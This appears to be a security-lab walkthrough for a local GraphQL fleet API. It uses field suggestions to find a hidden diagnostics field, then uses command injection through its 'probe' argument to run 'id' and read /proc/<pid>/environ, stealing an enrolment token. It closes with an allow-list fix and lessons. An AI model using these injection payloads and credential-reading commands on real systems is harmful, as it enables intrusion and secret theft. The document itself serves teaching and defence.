# Walkthrough — Fleet GraphQL: a hidden field named by suggestions

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql/fleet` ·
**Worker:** `fleet-gql-01` (Debian, `/bin/sh` = dash, Linux procfs)

## 1. Get a key and try the fleet endpoint

1. Sign in to NexaOps as `marcus.chen` and open **Developers** (or **My account → API access**). Copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
             --data-binary @- "$NX/graphql/fleet"; echo; }
   ```

2. The documented fleet query works:

   ```bash
   gql <<'EOF'
   {"query": "{ fleetAgents { name enrolled } }"}
   EOF
   ```

3. Introspection does not:

   ```bash
   gql <<'EOF'
   {"query": "{ __schema { queryType { fields { name } } } }"}
   EOF
   ```

   `GraphQL introspection has been disabled, but the requested query contained the field '__schema'.`

## 2. Let the server name its fields

4. Validation still runs before anything executes, and graphql-core helps a client that misspells a field. Ask
   for a field that sounds plausible:

   ```bash
   gql <<'EOF'
   {"query": "{ diagnostics }"}
   EOF
   ```

   `Cannot query field 'diagnostics' on type 'Query'. Did you mean 'agentDiagnostics'?` (`{ agentDiagnostic }`
   and `{ fleetDiagnostics }` give the same hint.)

5. Ask for the field itself, and then with a near-miss argument:

   ```bash
   gql <<'EOF'
   {"query": "{ agentDiagnostics }"}
   EOF
   gql <<'EOF'
   {"query": "{ agentDiagnostics(prob: \"uptime\") }"}
   EOF
   ```

   `Field 'agentDiagnostics' argument 'probe' of type 'String!' is required …` and
   `Unknown argument 'prob' … Did you mean 'probe'?`. The field takes one string, `probe`, and returns a list of
   strings.

## 3. Use the field normally

6. ```bash
   gql <<'EOF'
   {"query": "{ agentDiagnostics(probe: \"uptime\") }"}
   EOF
   ```

   `["up 4211 min", "load average: 0.41, 0.37, 0.30"]`. An unknown probe is more talkative:

   ```bash
   gql <<'EOF'
   {"query": "{ agentDiagnostics(probe: \"cpu\") }"}
   EOF
   ```

   `sh: 0: cannot open probes/cpu.sh: No such file` and `available probes: uptime, disk, memory, enrolment`. The
   probe name becomes part of a path handed to `sh` — very likely a command line.

7. ```bash
   gql <<'EOF'
   {"query": "{ agentDiagnostics(probe: \"enrolment\") }"}
   EOF
   ```

   `enrolment helper: running (pid 57)` — a long-running process on the gateway. Note its process id.

## 4. Execute the objective

8. Confirm the shell with a separator; `#` comments out the `.sh` the server appends. Variables keep the
   quoting simple:

   ```bash
   gql <<'EOF'
   {"query": "query($p: String!) { agentDiagnostics(probe: $p) }", "variables": {"p": "x; id #"}}
   EOF
   ```

   The answer contains `uid=10001(svc-agent) …`.

9. The enrolment token is not in a file and not in the gateway's own environment — `env` shows no token. But
   the helper received it in *its* environment, and on Linux `/proc/<pid>/environ` holds a process's environment
   (NUL-separated), readable by processes of the same user. `xargs -0 -n1` prints it one variable per line:

   ```bash
   gql <<'EOF'
   {"query": "query($p: String!) { agentDiagnostics(probe: $p) }", "variables": {"p": "x; xargs -0 -n1 < /proc/57/environ #"}}
   EOF
   ```

   One of the lines is `NEXAOPS_ENROL_TOKEN=enr_…`. Without the process id, read every process at once:
   `x; cat /proc/[0-9]*/environ | tr '\0' '\n' | grep ENROL #` (in JSON, write `\\0` and `\\n`).

The same request as raw HTTP:

```http
POST /graphql/fleet HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"query($p: String!) { agentDiagnostics(probe: $p) }","variables":{"p":"x; xargs -0 -n1 < /proc/57/environ #"}}
```

## How completion is detected

The worker knows the current token only as a SHA-256 digest. The Academy marks the lab solved when a
`fleet.diagnostics` response from `fleet-gql-01` (vulnerable mode) contains a value whose digest matches. The
token is rotated, and the helper restarted, on every reset.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `agentDiagnostics(probe: "uptime")` and the other three probes still work.
3. `x; xargs -0 -n1 < /proc/57/environ #` now answers `probe must be one of: uptime, disk, memory, enrolment.`

## Why the fix works

```python
if probe not in PROBES:                                  # uptime, disk, memory, enrolment
    raise UserError(PROBE_MESSAGE)
ctx.run(["sh", f"probes/{probe}.sh"])                    # execve(): the client's text never reaches a parser
```

Hiding a field (no docs, no introspection) is not access control: suggestions, client bundles and logs name it.
The deeper lesson is about Linux: an environment is not a vault. Any code running as the same user can read
`/proc/<pid>/environ`, so long-lived credentials belong in a file only the service's own user can read, or in a
secrets agent.
